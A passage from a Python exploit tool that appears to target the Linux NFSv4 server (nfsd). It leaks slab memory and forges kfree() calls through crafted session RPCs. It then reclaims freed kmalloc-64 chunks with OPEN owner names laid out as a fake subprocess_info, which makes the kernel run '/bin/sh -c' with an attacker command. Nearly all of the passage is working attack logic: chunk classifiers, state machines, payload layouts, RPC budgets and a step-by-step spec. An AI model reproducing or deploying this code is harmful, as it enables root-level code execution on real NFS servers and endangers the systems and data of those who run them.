                base = f1["nx"] - CN_NX - o2
                offer(base, "V3/xpt%d>%d" % (c1, c2),
                      2 if back == base + o1 + CN_NX else 1, "xpt_users pair")
    # ---- V4: a dead conn whose svc_xpt_user was list_del_init()ed keeps a
    #          self-pointer at +0x18 (nx == own+0x18) even after kfree().
    for c, off, cf, raw in conns:
        if cf["links_canon"]:
            continue
        nx = u64le(raw, CN_NX)
        if canon(nx) and nx % KM64 == CN_NX:
            # self-link + module cb + xp/ses/flags all canonical: weight 2
            offer(nx - CN_NX - off, "V4/self%d" % c, 2, "dead conn self-link")
        if u64le(raw, CN_PERS) == POISON1 and u64le(raw, CN_PERS_PREV) == POISON2:
            offer(nx - CN_NX - off, "V4p/self%d" % c, 2, "poisoned + self")
    if not votes:
        return None, [], rejects
    ranked = sorted(votes.items(),
                    key=lambda kv: (-max(w for _, w, _ in kv[1]),
                                    -sum(w for _, w, _ in kv[1]),
                                    -len(kv[1])))
    base, srcs = ranked[0]
    weight = max(w for _, w, _ in srcs)
    if len(ranked) > 1 and weight <= max(w for _, w, _ in ranked[1][1]):
        rejects.append(("ambiguous", "two bases of equal weight: %s"
                        % (a64(base), a64(ranked[1][0]))))
        return None, [], rejects
    if weight < 2 and len(srcs) < 2:
        rejects.append(("quorum", "one single-ended vote only: %s" % (srcs,)))
        return None, [], rejects
    return base, srcs, rejects


# ---------------------------------------------------------------------------
# L5. trust: what may have invalidated the page since the last leak
# ---------------------------------------------------------------------------
TRANSITIONS = {
    # (before, after) that our own actions explain
    ("ours_gi", "freed"), ("ours_gi", "name_live"), ("ours_gi", "conn_ours"),
    ("ours_gi", "conn_live"), ("ours_gi", "name_free"), ("freed", "name_live"),
    ("freed", "name_free"), ("freed", "conn_live"), ("freed", "ours_gi"),
    ("freed", "freed"), ("name_live", "freed"), ("name_live", "name_free"),
    ("name_free", "freed"), ("name_free", "name_free"), ("name_free", "name_live"),
    ("ours_gi", "ours_gi"), ("freed", "partial"), ("partial", "partial"),
    ("conn_ours", "freed"), ("conn_ours", "conn_ours"), ("conn_live", "freed"),
    ("conn_live", "conn_dead"), ("conn_dead", "freed"), ("conn_dead", "freed"),
    ("unreadable", "unreadable"), ("name_live", "name_live"),
}


def trust_diff(prev, now, caused=None):
    """Compare two leaks.  Returns (events, verdict, why).

    `caused` = chunks this protocol claims to have changed (c -> action).
    Anything else that moved is either SLUB housekeeping (a freepointer being
    rewritten inside a chunk we already classified as free) or a third party.
    """
    if prev is None or now is None:
        return [], "unknown", "no baseline"
    caused = caused or {}
    events = []
    if now.errors:
        return events, "abort", "leak invalid: %s" % (now.errors[0],)
    if prev.base is not None and now.base != prev.base:
        return events, "abort", "window base moved %s -> %s" % (
            a64(prev.base), a64(now.base))
    if prev.t_off != now.t_off:
        return events, "abort", "t_off moved %s -> %s" % (prev.t_off, now.t_off)
    unexplained = []
    for c, ch in now.chunks.items():
        old = prev.at(c)
        if old is None:
            continue
        if old.raw == ch.raw:
            continue
        ev = dict(c=c, before=old.kind, after=ch.kind, addr=ch.addr,
                  tag=caused.get(c))
        events.append(ev)
        if (old.kind, ch.kind) not in TRANSITIONS:
            unexplained.append(ev)
        if ch.kind in ("foreign", "ours_gi_shared", "conn_foreign"):
            unexplained.append(ev)
    if len(unexplained) >= 3:
        return events, "abort", "3+ unexplained chunk changes: %s" % (
            [(e["c"], e["before"], e["after"]) for e in unexplained][:4],)
    if unexplained:
        return events, "degraded", "unexplained: %s" % (
            [(e["c"], e["before"], e["after"]) for e in unexplained][:4],)
    return events, "ok", ""


def page_identity(win, ledger):
    """Is WP still the page we built?  Cheap, leak-only evidence."""
    if ledger is None:
        return True
    gis = [c for c, ch in win.chunks.items()
           if ch.kind == "ours_gi" and c in ledger.get("gi_idx", {})]
    same = sum(1 for c in gis if ledger["gi_idx"][c] == win.chunks[c].info["idx"])
    if gis and same == 0:
        return False
    return True




# ---------------------------------------------------------------------------
# L5b. the closed set of trust failures, and the only legal reaction to each
# ---------------------------------------------------------------------------
TRUST_CODES = {
    "echo_mismatch": (("echo",), "rearm",
                      "blob[0:4] != the arm reply's tail: the reply did not "
                      "come from the armed slot"),
    "short_reply": (("short",), "rearm",
                    "len(reply) < 4096: sl_datalen was not the arm's, or the "
                    "reply was truncated by nfsd4_check_drc_limit"),
    "t_off_moved": (("moved",), "rearm",
                    "the record grid says another page offset than at arm time"),
    "grid_broken": (("grid",), "select_other_candidate",
                    "visible slot records are not on the 0x60 grid"),
    "base_absent": ((), "anchor",
                    "no vote: every WP self-pointer is gone"),
    "base_moved": ((), "park",
                   "a base votes but it is not the base of the page we built"),
    "page_recycled": ((), "park",
                      "nothing in WP is recognisable any more: the slab page "
                      "went back to the buddy allocator"),
    "anchor_lost": ((), "anchor",
                    "the anchor chunk was reallocated; other chunks still "
                    "parse, so WP itself is alive"),
    "third_party": ((), "park",
                    "3+ chunk changes this protocol cannot explain: another "
                    "actor is allocating in WP"),
    "gi_shared": ((), "exclude_chunk",
                  "a group_info of ours has usage > 1: a second cred holds a "
                  "reference, freeing it would dangle"),
    "armed_slot_lost": ((), "disarm_and_park",
                        "the replay returned a status other than "
                        "nfserr_replay_cache: the armed slot was stored over or "
                        "the session was destroyed"),
    "lease_expired": ((), "restart",
                      "10052 BADSESSION / reset: the client lease expired and "
                      "the laundromat destroyed V; the GROUP_INFO cred may "
                      "already have faulted"),
}


def diagnose(prev, now, armed=None, status=None):
    """Map one leak + the replay status onto TRUST_CODES.  Pure."""
    if status is not None and status not in (E_REPLAY_CACHE, 0):
        if status in (E_BADSESSION, 10026):
            return "lease_expired", "status %s" % status
        if status not in (E_MISORDERED,):
            return "armed_slot_lost", "replay status %s" % status
    if now.errors:
        for code, (prefixes, _a, _w) in TRUST_CODES.items():
            if prefixes and now.errors[0][0] in prefixes:
                return code, "errors=%s" % (now.errors,)
    if prev is not None and prev.base is not None and now.base is None:
        alive = [ch for ch in now.chunks.values()
                 if ch.kind in ("ours_gi", "ours_gi_shared", "conn_ours",
                                "conn_live", "name_live")]
        return ("anchor_lost" if alive else "page_recycled",
                "%d recognisable chunk(s) left" % len(alive))
    if prev is not None and now.base is not None and prev.base is not None \
            and now.base != prev.base:
        return "base_moved", "%s -> %s" % (a64(prev.base), a64(now.base))
    ev, verdict, why = trust_diff(prev, now)
    if verdict == "abort":
        return "third_party", why
    shared = [ch for ch in now.chunks.values() if ch.kind == "ours_gi_shared"]
    if shared:
        return "gi_shared", "chunks %s" % [ch.c for ch in shared]
    if verdict == "degraded":
        return "third_party", why
    return None, ""


# ---------------------------------------------------------------------------
# L5c. lease budget and teardown
# ---------------------------------------------------------------------------
def keeper_due(t_last_renew, now, period=KEEPALIVE_S, lease=LEASE_S):
    """Should we spend 1 RPC renewing the client's lease?

    Every session of one client (carrier, OPEN session, V, all vehicles) dies
    with that client's lease, so ONE SEQUENCE on the carrier covers all of
    them.  Whether a *replay* renews the lease is unmeasured ([M] #4), so the
    protocol renews explicitly.
    """
    if t_last_renew is None:
        return True
    left = lease - (now - t_last_renew)
    return left <= lease - period


def plan_teardown(sessions, armed=None, x=None):
    """Ordered teardown.  `sessions` = {name: dict(kind=..., sid=..., ...)}.

    kind: 'carrier' | 'open' | 'victim' | 'vehicle' | 'x'
    `armed` = [dict(name, writer_slot, writer_seqid, t_slot, holds_group_info)]
    `x` = dict(freed=bool)  -- has A (the conn on that transport) been freed?
    """
    acts = []
    for a in armed or []:
        if a.get("holds_group_info"):
            acts.append(dict(op="disarm", sessions=a["name"],
                             slot=a["writer_slot"],
                             seqid=a["writer_seqid"] + 1,
                             why="the lease reaper would free_svc_cred("
                                 "GROUP_INFO) -> #PF on the RO page"))
        else:
            acts.append(dict(op="keep", sessions=a["name"], slot=a["t_slot"],
                             why="already gi=0: free-path safe"))
    for name, s in sessions.items():
        kind = s["kind"]
        if kind == "vehicle":
            if s.get("forged") and not s.get("destroyed"):
                acts.append(dict(op="destroy", sessions=name,
                                 why="a vehicle holding forged cr_principal must "
                                     "be destroyed exactly once"))
            else:
                acts.append(dict(op="keep", sessions=name,
                                 why="already destroyed (its frees happened)"))
        elif kind == "x":
            if (x or {}).get("freed"):
                acts.append(dict(op="park", sessions=name,
                                 why="A was freed: closing this fd runs "
                                     "__list_del_entry_valid on the SLUB "
                                     "freepointer (I3) -> fork a keeper"))
            else:
                acts.append(dict(op="close", sessions=name,
                                 why="the conn is intact: the kernel's own "
                                     "teardown is list-safe"))
        else:
            acts.append(dict(op="keep", sessions=name,
                             why="never destroy: its slots' creds and/or the "
                                 "stateowners' names are already freed"))
    return acts


def park_plan(fds, why):
    """The abort path: keep every fd alive in a child, free nothing."""
    return dict(op="park", fds=list(fds), why=why,
                note="fork(); child sleeps forever holding the fds; parent "
                     "exits without freeing or closing anything.  Exiting with "
                     "the fds would close them (I3).")


# ---------------------------------------------------------------------------
# L0b. the anchor: WP must contain a pointer to itself, or no leak has a base
# ---------------------------------------------------------------------------
MAX_BIND = 4


class AnchorSM:
    """Acquire and keep one WP self-pointer so that *every* leak votes a base.

    At t_off = 0xF60 the window starts at t+0x47 and the last slot object ends
    at 0xFC0, so no slot record is ever visible: vote V1 is unavailable by
    construction.  The base must come from a pointer WP holds to itself:

      V2  two conns of one session on two transports (cn_persession couple).
          Persistent: layout_A keeps A's real cn_persession, so the couple
          survives step 3 (A.pers still points at B).
      V4  one dead conn.  svc_delete_xprt -> call_xpt_users -> list_del_init
          leaves u.list.next = u.list.prev = &u, i.e. the chunk holds its own
          address at +0x18; kfree() only clobbers +0x20.  Survives exactly
          until the chunk is reallocated -- enough to bootstrap.

    Order: try V2 (bind more transports to the session, 1 RPC each) because it
    is the one that survives; fall back to V4 (close the one conn we have) to
    bootstrap the first base.  A closed socket is not a hazard: its conn is
    intact, so the kernel's own teardown frees it correctly (contrast I3).
    """

    def __init__(self, max_bind=MAX_BIND):
        self.binds = 0
        self.max_bind = max_bind
        self.mode = None

    def step(self, win):
        if win.errors:
            return dict(op="abort", why="leak invalid: %s" % (win.errors[0],))
        if win.ok:
            return dict(op="done", why="base voted (%d vote source(s))"
                        % len(win.votes))
        conns = [ch for ch in win.chunks.values()
                 if ch.kind in ("conn_ours", "conn_live", "conn_foreign")]
        ours = [ch for ch in conns if ch.kind == "conn_ours"]
        if not ours:
            self.mode = "socket"
            return dict(op="socket",
                        why="no conn of ours in WP: create one (2 RPC)")
        if self.binds < self.max_bind:
            self.binds += 1
            self.mode = "pair"
            return dict(op="bind", why="bind one more transport to the session "
                                       "(%d/%d) to form the V2 couple"
                        % (self.binds, self.max_bind))
        self.mode = "bootstrap"
        return dict(op="close_socket", addr=ours[0].addr,
                    why="bind budget out: close one conn; the kernel's teardown "
                        "leaves the V4 self-link behind")


# ---------------------------------------------------------------------------
# L3. step 2 -- conn landing
# ---------------------------------------------------------------------------
class Landing:
    """Free one group_info G, then hand G to exactly one nfsd4_conn.

    Mechanics that matter:
      * the kfree of G puts WP at the head of the per-CPU *partial* list and G
        at the head of WP's freelist, so the first allocation that reaches WP
        gets G;
      * an nfsd4_conn is created by alloc_conn() inside CREATE_SESSION, exactly
        one per (xprt, session) pair -- so a fresh socket with EXCHANGE_ID +
        CREATE_SESSION(1 slot) allocates exactly one kmalloc-64 object;
      * a *misplaced* conn is never kfree()d (I3).  It is disposed by closing
        its socket: svc_delete_xprt -> call_xpt_users -> list_del_init(u) ->
        nfsd4_conn_lost -> nfsd4_del_conn -> list_del_rcu + kfree.  The kernel
        performs the free, correctly, and the chunk becomes reusable.
    """

    def __init__(self):
        self.g = None
        self.attempt = 0
        self.log = []              # ordered [action, verdict] for the report

    def choose_pad(self, win):
        """Pick the landing pad: chunk G (becomes the conn) + S, T (its two
        following chunks).

        Two ways to own the pad:
          'gi'    G is a live group_info we own; we kfree it and the conn takes
                  it (the normal path, 1 forged DESTROY).
          'head'  G is *already* the head of WP's freelist and its two
                  following chunks are not live objects; no free at all is
                  needed -- the next conn takes it.  Only decidable once
                  s->random is known (step 3), so it is a repair path.
        Either way S/T must be displaceable by an OPEN (ours_gi or already
        free); a live conn or an unknown object at +0x40/+0x80 disqualifies the
        pad.

        A is always the LOWEST chunk of the pad so that S=A+0x40, T=A+0x80.
        """
        def ok_tail(c):
            n1, n2 = win.at(c + 1), win.at(c + 2)
            if not n1 or not n2:
                return False
            good = ("ours_gi", "freed", "gi_dead", "name_free", "conn_dead")
            return n1.kind in good and n2.kind in good

        runs = [r for r in win.run_of(3, "ours_gi") if ok_tail(r[0])]
        best = None
        for r in runs:
            idxs = [win.chunks[c].info["idx"] for c in r]
            score = (0, max(idxs), r[0])
            if best is None or score < best[0]:
                best = (score, dict(chunks=r, idxs=idxs, pad="gi",
                                    G=win.chunks[r[0]].addr,
                                    S=win.chunks[r[1]].addr,
                                    T=win.chunks[r[2]].addr))
        if best:
            return best[1], ""
        head = win.free_head()
        if head is not None and ok_tail(head):
            r = [head, head + 1, head + 2]
            return dict(chunks=r, idxs=[win.chunks[c].info.get("idx") for c in r],
                        pad="head", G=win.chunks[head].addr,
                        S=win.chunks[head + 1].addr,
                        T=win.chunks[head + 2].addr), ""
        return None, "no landing pad: no 3-run of live group_infos and no free head"

    # kept as the historical name used by SPEC2/chain2
    choose_g = choose_pad

    def step(self, win, caused=()):
        """One decision for the current leak."""
        if not win.ok:
            return dict(op="abort", why="leak unusable: %s" % (win.errors or
                                                               ["no base vote"]))
        if self.g is None:
            g, why = self.choose_pad(win)
            if not g:
                return dict(op="abort", why=why)
            self.g = g
            if g["pad"] == "head":
                return dict(op="socket", pad="head",
                            why="G is already the freelist head; no kfree needed")
            return dict(op="free_gi", addr=g["G"], expect="freed",
                        note="forged kfree of G=%s (one-op DESTROY)" % a64(g["G"]))
        # G chosen: did a conn arrive?
        ch = win.chunk_of(self.g["G"])
        if ch is None:
            return dict(op="abort", why="G left the window")
        if ch.kind == "conn_ours":
            return dict(op="adopt", A=ch.addr, S=ch.addr + KM64,
                        T=ch.addr + 2 * KM64, why="conn landed at G",
                        singleton=ch.info["singleton"],
                        neighbours=[win.at(ch.c + 1), win.at(ch.c + 2)])
        if ch.kind == "conn_live":
            # a conn but not singleton: someone else bound this xprt, or this
            # is not our socket.  Never adopt, never free: close the socket.
            return dict(op="close_socket", addr=ch.addr,
                        why="conn at G but xpt_users not singleton")
        if ch.kind in ("freed", "gi_dead"):
            if self.attempt >= MAX_LAND:
                return dict(op="abort", why="landing budget exhausted (G still free)")
            self.attempt += 1
            return dict(op="socket", why="G free, create one single-conn socket")
        if ch.kind in ("name_live", "name_free", "foreign"):
            return dict(op="replan", why="G consumed by %s, pick another G"
                        % ch.kind)
        if ch.kind == "ours_gi":
            # the forged kfree missed: G is still a live group_info
            return dict(op="abort", why="kfree(G) missed; a second kfree of a "
                                        "live chunk would be a new free of a "
                                        "live object")
        return dict(op="abort", why="G holds %s" % ch.kind)

    @staticmethod
    def attribute(win, previous, created):
        """Which socket caused the landing?  `created` = the sockets opened
        since the last trusted leak, in order.

        One socket per leak cycle makes this exact: the conn that appeared is
        the one CREATE_SESSION of the last socket allocated.  After a lost
        leak (previous is None or the trust diff degraded) no attribution is
        possible -- every socket in `created` is then ambiguous and must be
        disposed by close (a live conn's teardown is list-safe), never adopted.
        """
        fresh = [ch for ch in win.chunks.values() if ch.kind == "conn_ours"]
        if not fresh:
            return dict(socket=None, ambiguous=list(created),
                        why="no conn of ours in WP")
        if previous is None or len(created) != 1:
            return dict(socket=None, ambiguous=list(created),
                        why="%d socket(s) unaccounted for" % len(created))
        old = previous.chunk_of(fresh[0].addr)
        if old is not None and old.kind == "conn_ours":
            return dict(socket=None, ambiguous=list(created),
                        why="that chunk was already a conn before the socket")
        return dict(socket=created[0], ambiguous=[], why="causality is exact")

    @staticmethod
    def verdict(win, G):
        """After one socket: what happened, and to which chunk?"""
        changed = [ch for ch in win.chunks.values() if ch.kind == "conn_ours"]
        if not changed:
            return "no_conn"
        g = win.chunk_of(G)
        if g is not None and g.kind == "conn_ours":
            return "at_G"
        return "at_other:%d" % changed[0].c

    @staticmethod
    def adopt_ok(win, c):
        """Adopt a misplaced conn at chunk c?  Needs live gi neighbours."""
        n1, n2 = win.at(c + 1), win.at(c + 2)
        if not n1 or not n2:
            return False, "neighbours outside the window"
        if n1.kind != "ours_gi" or n2.kind != "ours_gi":
            return False, "neighbour is %s/%s" % (n1.kind, n2.kind)
        return True, ""


# ---------------------------------------------------------------------------
# L4. step 3 -- reclaim state machine
# ---------------------------------------------------------------------------
class ReclaimSM:
    """Place layout_A at A, layout_S at S, layout_T at T, watching every step.

    The only kfree this machine performs is on a chunk it classified
    `ours_gi` (a live group_info we own, usage==1, full magic set) or on the
    designated conn A in the same compound that reallocates it.  Everything
    else is refused.
    """

    def __init__(self, targets, want, names, ctx):
        """targets = {'A':addr,'S':addr,'T':addr}; want = same keys -> the
        64-byte payload we insist on; names = the generator from
        `build_names()` (kind,nonce -> payload, and payload -> kind)."""
        self.t = dict(targets)
        self.want = {self.t[k]: v for k, v in want.items()}
        self.kind = {self.t[k]: k for k in self.t}
        self.names = names
        self.ctx = ctx
        self.step_count = {k: 0 for k in self.t}
        self.repairs = {k: 0 for k in self.t}
        self.opens = 0
        self.done = {k: False for k in self.t}
        self.dead = {}
        self.a_freed = False

    # -- the per-position decision -------------------------------------
    def decide(self, win, key):
        addr = self.t[key]
        ch = win.chunk_of(addr)
        if ch is None:
            return dict(op="abort", why="%s left the window" % key)
        if ch.kind == "unreadable" or ch.kind == "partial":
            return dict(op="abort", why="%s partially visible, cannot verify" % key)
        if chunk_is(ch.raw, self.want[addr], self.kind[addr]):
            return dict(op="done", why="%s holds layout_%s" % (key, self.kind[addr]))
        if ch.kind == "ours_gi":
            return dict(op="free_gi", addr=addr,
                        why="%s is a live group_info we own (usage=1)" % key)
        if ch.kind == "name_live":
            return dict(op="release_or_free", kind=ch.info["kind"], addr=addr,
                        why="%s holds our layout_%s (referenced by a "
                            "stateowner)" % (key, ch.info["kind"]))
        if ch.kind == "conn_ours":
            if key == "A" and not self.a_freed:
                return dict(op="free_conn_inline", addr=addr,
                            open_kind=self.kind[addr],
                            why="A is the conn we built: free + OPEN in ONE "
                                "compound (LIFO exact, I3)")
            return dict(op="abort", why="unexpected conn at %s" % key)
        if ch.kind in ("conn_live", "conn_foreign"):
            return dict(op="abort", why="%s holds a live conn (%s): freeing a "
                                        "live conn dangles xpt_users" % (key, ch.kind))
        if ch.kind in ("gi_dead", "freed", "name_free", "conn_dead"):
            # OPEN is not destructive: it can only land on a chunk SLUB really
            # considers free, so a wrong guess costs RPCs, never memory.
            return dict(op="open", why="%s is not a live object (%s)"
                        % (key, ch.kind))
        if ch.kind == "ours_gi_shared":
            return dict(op="abort", why="%s group_info usage>1: another ref "
                                        "would be dangling" % key)
        return dict(op="abort", why="%s holds %s" % (key, ch.kind))

    def next_action(self, win):
        """Order: A until it lands, then S, then T (measured 0 repairs)."""
        for key in ("A", "S", "T"):
            if self.done[key]:
                continue
            if self.dead.get(key):
                return dict(op="abort", why="%s dead: %s" % (key, self.dead[key]))
            self.step_count[key] += 1
            if self.step_count[key] > MAX_STEPS.get(key, 60):
                return dict(op="abort", key=key, why="%s out of steps" % key)
            act = self.decide(win, key)
            act["key"] = key
            return act
        return dict(op="verify", why="all three positions hold their layout")

    def apply(self, key, act):
        """Book-keeping for the action we are about to send."""
        if act["op"] == "done":
            self.done[key] = True
        elif act["op"] == "open":
            self.opens += 1
            if self.opens > MAX_OPEN_A + 2 * MAX_OPEN_ST:
                raise LeakAbort("budget", "OPEN budget exhausted")
        elif act["op"] in ("free_gi", "free_conn_inline"):
            if act["op"] == "free_conn_inline":
                self.a_freed = True
            self.repairs[key] += 1
            if self.repairs[key] > MAX_REPAIR:
                raise LeakAbort("budget", "%s repair budget exhausted" % key)
        elif act["op"] in ("abort",):
            self.dead[key] = act["why"]


def chunk_is(raw, layout, name=None):
    """Exact payload match with the per-name nonce field masked (chain2:672)."""
    if raw is None or len(raw) < len(layout):
        return False
    mask = NONCE_FIELD.get(name)
    b, e = bytearray(raw[:len(layout)]), bytearray(layout)
    if mask:
        o, n = mask
        b[o:o + n] = e[o:o + n] = bytes(n)
    return bytes(b) == bytes(e)


NONCE_FIELD = {"A": (0x34, 4), "S": (0x38, 8), "T": (0x23, 1)}


# ---------------------------------------------------------------------------
# layouts (chain_fable.py:800-860; T uses the measured tag-byte variant)
# ---------------------------------------------------------------------------
def name_A(links, xp, ses, cumh, nonce):
    """A == subprocess_info base?  No: u = A+0x18, so sub_info = A+0x18.

    0x00 cn_persession.next   real (== ses+0x98)   [only nfsd4_del_conns]
    0x08 cn_persession.prev   real
    0x10 cn_xprt              real
    0x18 u.list.next          xp+0x1e0  (singleton head)
    0x20 u.list.prev          xp+0x1e0  (== the SLUB freepointer slot)
    0x28 u.callback           call_usermodehelper_exec_work
    0x30 cn_session           low half real (nfsd4_conn_lost only)
    0x34 nonce                upper half of cn_session -- never read on our
                              paths, this is what makes every OPEN unique
    0x38 cn_flags == sub_info->complete == NULL
    """
    b = bytearray(CN_SIZE)
    head = xp + XPT_USERS_OFF
    struct.pack_into("<QQQQQQQ", b, 0, links["pers"], links["persp"], xp,
                     head, head, cumh, ses & 0xFFFFFFFF)
    struct.pack_into("<I", b, 0x34, nonce & 0xFFFFFFFF)
    struct.pack_into("<Q", b, 0x38, 0)
    return bytes(b)


def name_S(t, sh, nonce):
    """S == sub_info+0x28: path/argv/envp/wait/init/cleanup/data."""
    b = bytearray(CN_SIZE)
    struct.pack_into("<QQQ", b, 0x00, sh, t, t + 0x18)     # path argv envp
    struct.pack_into("<Q", b, 0x18, 0)                     # wait|retval
    struct.pack_into("<Q", b, 0x20, 0)                     # init
    struct.pack_into("<Q", b, 0x28, 0)                     # cleanup
    struct.pack_into("<Q", b, 0x30, 0)                     # data
    struct.pack_into("<Q", b, 0x38, nonce & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def name_T(t, sh, cmd, tag=0):
    """T == argv[] + strings:  argv[0]=/bin/sh argv[1]=T+0x20("-c")
    argv[2]=T+0x24(cmd) argv[3]=NULL==envp[0]; tag byte at 0x23 keeps every
    owner name distinct and is not part of any argument."""
    if b"\x00" in cmd:
        raise ValueError("NUL in cmd")
    if 0x24 + len(cmd) + 1 > 0x40:
        raise ValueError("cmd too long: %d (max 27)" % len(cmd))
    b = bytearray(CN_SIZE)
    struct.pack_into("<QQQQ", b, 0x00, sh, t + 0x20, t + 0x24, 0)
    b[0x20:0x23] = b"-c\x00"
    b[0x23] = tag & 0xFF
    b[0x24:0x24 + len(cmd)] = cmd
    b[0x24 + len(cmd)] = 0
    return bytes(b)


class Names:
    """Nonce-bearing layout generator + the payload -> kind lookup the
    classifier needs (`Ctx.names`).  Every OPEN must carry a payload that was
    never sent before: nfsd allocates nothing for a duplicate owner name, so a
    repeated name would silently desynchronise the allocation count."""

    def __init__(self, links, xp, ses, cumh, sh, cmd, table):
        self.links, self.xp, self.ses = links, xp, ses
        self.cumh, self.sh, self.cmd = cumh, sh, cmd
        self.table = table              # payload -> 'A'/'S'/'T'
        self.n = 0

    def _next(self):
        self.n += 1
        return self.n

    def A(self):
        v = name_A(self.links, self.xp, self.ses, self.cumh, self._next())
        self.table[v] = "A"
        return v

    def S(self, t):
        v = name_S(t, self.sh, 0x5300_0000_0000 | self._next())
        self.table[v] = "S"
        return v

    def T(self, t):
        v = name_T(t, self.sh, self.cmd, self._next() & 0xFF)
        self.table[v] = "T"
        return v

    def of(self, kind, t=None):
        return {"A": self.A, "S": lambda: self.S(t), "T": lambda: self.T(t)}[kind]()


# ---------------------------------------------------------------------------
# cost model (--spec prints it; the selftest asserts the invariants)
# ---------------------------------------------------------------------------
COST = dict(
    exchange_id=1,
    create_session=1,
    sequence=1,
    leak=1,                 # ONE replay of the armed slot
    open=1,                 # ONE OPEN(64-byte owner name)
    mark=1,                 # ONE 21-byte discovery mark
    probe=1,                # ONE probe SEQUENCE
    prime_slot=1,           # ONE cachethis=0 store
    destroy=1,              # ONE one-op DESTROY_SESSION
    socket=3,               # NULLPROC? + EXCHANGE_ID + CREATE_SESSION(1 slot)
)


def vehicle_cost(pairs=1, slots=12, probes=12):
    """CREATE + prime + discovery + forge stores + DESTROY."""
    return (COST["create_session"] + slots * COST["prime_slot"]
            + (1 + probes) * (COST["mark"] + COST["probe"]) // 2 * pairs
            + pairs * COST["sequence"] + COST["destroy"])


def budget(k_measured=K_MAX):
    return dict(
        boot=8,
        victim_create=1,
        victim_prime=42,
        discovery_marks=42,
        discovery_probes=42 * 42,
        discovery_repair=2 * 31,
        arm_candidates=MAX_ARM_TRIES * 3,
        arm_disarm=MAX_ARM_TRIES,
        anchor=MAX_BIND + 2 * COST["socket"] + MAX_BIND * COST["leak"],
        landing=MAX_LAND * (vehicle_cost(1) + MAX_SOCKETS * COST["socket"]
                            + MAX_SOCKETS * COST["leak"]),
        step3_free=vehicle_cost(3),
        step3_opens=3 + 2 * k_measured,
        step3_repair=MAX_REPAIR * (vehicle_cost(1) + 1),
        step3_verify=2,
        lease_keepalives=8,
        total_typical=8 + 1 + 42 + 42 + 300 + 62 + 3 * 6 + 3 + 30 + 60 + 6 + 10 + 8,
        total_worst=8 + 1 + 42 + 42 + 1764 + 62 + MAX_ARM_TRIES * 4
                    + MAX_LAND * (vehicle_cost(1) + 8 * 4)
                    + vehicle_cost(3) + 3 + 2 * k_measured
                    + 4 * (vehicle_cost(1) + 1) + 2 + 8,
    )


# ---------------------------------------------------------------------------
# the ordered algorithm (--spec)
# ---------------------------------------------------------------------------
SPEC = r"""
L0  boot  (8-10 RPC, once)
    C0: EXCHANGE_ID -> clid                                   1
        CREATE_SESSION(clid, 4 slots, cached=100) -> carrier  1
        RECLAIM_COMPLETE, retry on 10008 JUMPBOX (1 per try)  1+
        CREATE_SESSION(clid, 4 slots) -> opensid              1
        PUTROOTFH + LOOKUP srv/nfs/shared + GETFH             1-3
        OPEN(19-byte owner) + CLOSE sanity                    2
    Everything later rides C0, so one client => one lease => one keeper.

L0b anchor  (the gate that does not exist in the kcore chain)
    1  leak.  t_off comes from the record grid (89-byte prefix => t_off 0xF60)
       and the chunk classes are content-only -- no address is needed yet.
    2  AnchorSM.step():
         base voted                       -> go to L1
         no conn of ours in WP            -> socket: EXCHANGE_ID + CREATE_SESSION
                                             (1 slot)               2 + 1 leak
         >=1 conn of ours, no vote        -> bind: BIND_CONN_TO_SESSION(sid) on
                                             a fresh transport      1 + 1 leak
                                             (<= MAX_BIND times: the couple
                                             gives a persistent V2 anchor)
         bind budget out                  -> close_socket: the kernel teardown
                                             leaves u.list self-links, i.e.
                                             address-at-+0x18 (V4)  0 + 1 leak
    Budget: 2*MAX_BIND binds + MAX_BIND leaks.  No base => no free, ever.

L1  victim + arm
    3  V = CREATE_SESSION(C0, 42 slots, cached=100)                 1
    4  prime i: SEQUENCE(V, 1, cachethis=0, slot=i), AUTH_UNIX(
       uid=5000+i, gid=0, 14 gids = Magic.sets[i])                  42
       -> 42 live kmalloc-64 group_infos, usage==1, zero OOB bytes
    5  discovery: mark(w)=SEQ(V, sl_seqid(w)+1, ct=1, slot=w, 21B tag),
       probe(k)=SEQ(V, MARKSEQ, ct=1, slot=k) for every k              42+42*42
       A hit (10076) proves Succ(w)=k, i.e. k's object is w's +0x60.  Mark
       order is descending address (chain2.mark_order) so fewer slots are hit.
    6  repair every marked successor: SEQ(V, seqid(w)+1, ct=1, slot=w,
       disarm(gi=0)) then SEQ(V, seqid(k)+1, ct=0, slot=k, AUTH_UNIX)  2 x ~31
    7  arm candidates: a slot that is nobody's successor is a page-terminus
       candidate; 0xF60 is one of them.  For each candidate, in order:
         arm   SEQ(V, seqid(w)+1, ct=1, slot=w, 64B arm tag)
               + a 42B short tag if the reply is not 10067 (both leave
               sl_status = nfserr_replay_cache)                        2
         sl_seqid := u32le(arm_reply_body[25:29])   -- computed, not guessed
         replay SEQ(V, sl_seqid, ct=1, slot=t)                         1
         PageModel(blob): t_off from the grid, classes, base votes
       Keep the candidate whose page we want (a vote, >=3 live gis, the most
       visible chunks); disarm the others (1 store each on THEIR writer)  1
    8  gate: base voted AND (record-grid consistent) AND >=3 ours_gi.
       If the KASLR text slide is required for the trigger, check it here
       (gate G0, SPEC2 8.1) -- before any free.

L2  landing  (<= MAX_LAND attempts)
    9  Landing.choose_pad(): a 3-run of ours_gi (pad='gi'), or -- when
       s->random is already known -- the freelist head whose next two chunks
       are displaceable (pad='head', no kfree at all).
   10  pad='gi': forge the kfree of G: vehicle = CREATE_SESSION(C0, 12),
       prime 0-gid creds, discover ONE adjacent (src -> dst) pair, store
       cr_principal=G on src, DESTROY one-op                          ~17
       Ctx.rnd derived from >=2 consecutive frees (D2) verifies G is free.
   11  loop (<= MAX_SOCKETS): one socket = EXCHANGE_ID + CREATE_SESSION(1)
       (3 RPC) then a leak (1):
         conn_ours at G, singleton        -> adopt  A=G, S=G+0x40, T=G+0x80
         conn_ours at c != G, and c+1,c+2 -> adopt those three
         conn at G not singleton          -> close that socket (kernel frees
                                             it correctly; never kfree, I3)
         G free / gi_dead                 -> next socket
         G holds a name or a foreign obj  -> replan with another G
         G still ours_gi                  -> abort (the forge missed; a second
                                             kfree would be a new free)
   12  after A exists: AnchorSM again -- bind a transport to A's session until
       the second conn lands in WP (the persistent V2 couple).

L3  reclaim
   13  one compound: SEQUENCE(carrier, ct=0) + DESTROY(vehicle3)
       + OPEN(layout_A) + OPEN(layout_S) + OPEN(layout_T)              1
       The vehicle's slots free T, S, A (descending address), so the page's
       freelist becomes  A -> S -> T -> <pre-existing chain>.
   14  loop: leak (1) then ReclaimSM.next_action():
         done                         -> next position
